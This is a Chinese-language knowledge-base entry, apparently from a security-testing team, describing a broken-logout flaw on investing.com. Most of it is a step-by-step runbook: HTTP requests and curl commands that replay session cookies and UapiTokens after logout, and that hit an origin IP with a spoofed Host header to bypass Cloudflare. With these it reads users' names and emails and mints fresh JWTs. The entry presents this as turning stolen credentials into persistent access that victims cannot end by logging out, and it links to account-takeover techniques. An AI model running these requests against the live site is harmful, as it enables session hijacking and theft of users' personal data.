# investing.com 会员登出端点不撤销服务端会话

## 一句话

`GET /members-admin/logout?logoutToken=<32hex>` 只回 `302` + `Set-Cookie: accessToken=deleted; ses_id=deleted`
（并新发一个 ses_id），**服务端会话一条都不吊销**：

- 注销请求所带的 ses_id → 注销后仍 200 渲染会员设置页（含姓名 + 新 logoutToken）
- 注销前已被轮换掉的旧 ses_id（>5.5 分钟）→ 仍 200，仍解析为同一用户
- 注销响应新下发的 ses_id → 仍 200，仍解析为同一用户
- 旧 ses_id 打 `api.investing.com /api/users/info` → 200/423B，直接读回 userId + 姓名 + **email**
- 同账号 `UapiToken` 在 `/session`、`investing.auth.Auth/Login (Type=UAPI)`、`/api/users/info` 三面注销后仍全部 200（可继续换发新 JWT）
- `logoutToken` 本身完全不校验：换成随机 32hex，302 同 Location、Set-Cookie 序列同型，归一化后响应头 40 行对 40 行一致

## 为什么值钱

任何被盗/泄露的 ses_id 或 UapiToken（含 XSS 可读的非 HttpOnly accessToken 内嵌的 UapiToken）
在受害者**主动登出之后**依然长期可用 —— 受害者无法通过「登出」止血，只能改口令/求客服强杀。
这是把「一次凭据泄露」升级为「持久化访问」的那一步。

## 前置条件

| 项 | 说明 |
|---|---|
| 账号 | 一个 www 会员账号（受控账号即可；自建链见 register_anon + patch_user + SignInByEmail） |
| 凭据 | 该账号当前的 `ses_id`（HttpOnly）或 `UapiToken`；以及 `accessToken`（非 HttpOnly JWT） |
| 网络 | `--noproxy '*'`；打源站 LB 时 URL 用 IP 字面量 + Host 头、不发 SNI |
| 节奏 | 单线程，请求间隔 ≥1.2s，只做只读探测 |

## 步骤 0 — 登录（拿 ses_id / accessToken）

```http
POST https://www.investing.com/members-admin/auth/SignInByEmail
Content-Type: application/x-www-form-urlencoded

email=<ACCOUNT_EMAIL>&password=<REDACTED>&logintoken=12345&includeTranslations=true&onAuthCompleteAction=%7B%22type%22%3A%22topBar%22%7D
```

期望：`200 / 108B {"response":"OK"}`；Set-Cookie 下发 `ses_id`（HttpOnly）与 `accessToken`（非 HttpOnly，724~732B HS256 JWT，payload 内含 `UapiToken` claim）。

## 步骤 1 — 取真实 logoutToken，确认会话处于登录态

```http
GET https://www.investing.com/members-admin/settings-edit-user-details
Cookie: ses_id=<SES_ID>
Accept: text/html
```

期望：`200 / 约 216032B`，正文含：

```html
<span class="myAccount topBarText"><NAME></span>
userHasPhoneRegistered=1
logoutToken=<32HEX>
```

同时响应 `Set-Cookie` 会**轮换**出一个新 ses_id（记为 S2；原来的记为 S1，稍后用来证明旧值也活着）。

## 步骤 2 — 发注销

```http
GET https://www.investing.com/members-admin/logout?logoutToken=<32HEX>
Cookie: ses_id=<S2>; accessToken=<JWT>; udid=<UDID>
Referer: https://www.investing.com/members-admin/settings-edit-user-details
```

期望：

```
HTTP/1.1 302 Found
Location: https://www.investing.com/members-admin/settings-edit-user-details
Set-Cookie: accessToken=deleted; Max-Age=0; ...
Set-Cookie: ses_id=deleted; Max-Age=0; ...
Set-Cookie: ses_id=<S3>   ← 另发一个新会话
```

看起来「登出成功」了。

## 步骤 3 — 注销后重放（主判据）

对同一个设置页分别投三种 ses_id：

| 投的凭据 | 期望 |
|---|---|
| S2（注销请求所用） | 200 / 216035B，仍含 myAccount 姓名 + **新的** logoutToken |
| S1（注销前已被轮换，等 ≥5min 再打） | 200 / 216035B，仍是本人 |
| S3（注销响应新下发） | 200 / 216036B，仍是本人 |

阴性对照（缺一不可）：

| 输入 | 期望 |
|---|---|
| 随机 ses_id 打设置页 | `302 /members-admin/login?return_to=…` |
| 无 Cookie 打 www | CF `403 / 5816B` |
| 随机 ses_id 打 api | `403 / 31B {"@errors":["ses-id rejected"]}` |

三次全 200 且阴性对照明确 → 服务端会话未撤销，排除「兜底页渲染」。

## 步骤 4 — 注销后凭据仍能读用户 PII

```bash
curl -sk --noproxy '*' \
  -H 'Host: api.investing.com' -H 'Accept: application/json' \
  -H "ses-id: <S1 或 S2>" \
  https://35.201.99.42/api/users/info
```

期望：`200 / 423B`

```json
{"userId":<UID>,"firstName":"<NAME>","lastName":"<NAME>","email":"<EMAIL>",
 "settings":{"quotes_box":...,"tech_summary_box":...,"time_zone_gmt":...,"time_zone_id":...,"time_zone":...}}
```

UapiToken 三面（注销后仍全 200）：

```bash
# 1) 会话自检
curl -sk --noproxy '*' -H 'Host: auth.api.investing.com' \
  -H "ses-id: <UAPITOKEN>" https://35.201.99.42/session
# → 200 / 21B {"user_id":<UID>}

# 2) 换发新 JWT
curl -sk --noproxy '*' -H 'Host: auth.api.investing.com' \
  -H 'Content-Type: application/json' -H 'domain-id: www' \
  -X POST --data '{"Token":"<UAPITOKEN>","Type":"UAPI"}' \
  https://35.201.99.42/investing.auth.Auth/Login
# → 200 / 993B {"Token":"eyJhbGciOiJIUzI1NiIs..."}

# 3) 读资料
curl -sk --noproxy '*' -H 'Host: api.investing.com' -H 'Accept: application/json' \
  -H "ses-id: <UAPITOKEN>" https://35.201.99.42/api/users/info
# → 200 / 423B 含 email
```

注意：`Type` 必须是 `UAPI`；`Type: Session` 分支只收 JWT，会 `403 token contains an invalid number of segments`。

## 步骤 5 — 证明 logoutToken 不被校验

把注销请求里的 `logoutToken` 换成一个随机 32hex 再发一次：

```
GET https://www.investing.com/members-admin/logout?logoutToken=<RANDOM_32HEX>
```

判据：`302` 同 Location，`Set-Cookie` 序列同型；把 `Date` / `CF-Ray` / 随机 cookie 值归一化后，
与真实 token 的响应头逐行对比完全一致（本例 40 行 vs 40 行 Compare-Object 无差异）。

结论：该参数既不做 CSRF 校验，也不做会话定位；登出请求的「合法性」完全取决于携带的 Cookie。

## 根因

- `members-admin` 的 logout 实现只做浏览器侧清理（`Max-Age=0` + 302 回原页），没有向会话存储下发 delete/invalidate；
- 会话存储按 `ses_id` 索引且**不滚动过期**，也不因轮换而废弃旧值（旧值 >5.5 分钟仍有效）；
- UapiToken 是另一套下游凭据，与 www 登出动作完全解耦（见 KB 873：它是 accessToken JWT 里的 claim）；
- logoutToken 是模板渲染出来的装饰性字段，服务端不比对。

## 能力边界（别越界宣称）

- `/api/users/info` 的 423B 投影只有 `email` / 姓名 / `settings`，**没有 phone/mobile 类字段**；
- 设置页只暴露 `userHasPhoneRegistered=1` 这种布尔标志，不含号码本身；
- UapiToken 不是通用令牌：endpoints 网关（`Bearer` → 401 invalid auth data）、AppApi（`x-token` → 136B user not exist）、www members-admin 的其它路径均拒绝。

## 失败原因对照

| 现象 | 原因 | 处置 |
|---|---|---|
| 设置页 302 → /members-admin/login | ses_id 真失效，或本来就是随机值 | 回到步骤 1 确认初始 200/216KB |
| api 返回 CF 403 / 5816B | 走了代理或带了 SNI，被打回 Cloudflare | 加 `--noproxy '*'`，URL 用 IP 字面量 + Host 头 |
| api 403 `ses-id rejected` | 头名写成了 `ses_id`，或串被轮换 | 头名必须是 `ses-id`（短横线） |
| 注销请求回 200 而非 302 | 少了 Referer / 带了异常 Cookie | 补齐 Referer 与 accessToken、udid |
| 换票 403 `invalid number of segments` | `Type` 用了 Session | 改 `{"Type":"UAPI"}` |
| 200 但没有 email 字段 | 拿错服务投影 | 认准 423B 的 users 服务返回 |

## 关联条目

- KB 786 `investing-auth-api-sesid-to-jwt-exchange-origin-lb`：ses_id → JWT 换票 + 源站 LB 直连手法
- KB 873 `investing-accesstoken-uapitoken-claim-longlived-session-cred`：UapiToken 的长期性与能力边界
- KB 780 `investing-com-signinbyemail-weakpass-sesid-account-takeover`：拿 ses_id 的入口
- 本条补的是「登出不能止血」：前三条讲怎么拿到凭据、凭据多长命，本条讲拿到后受害者登出也无济于事

## 清理

测试完对自建账号走一次口令重置/改密（触发服务端会话重建的路径），不要让测试会话长期挂着。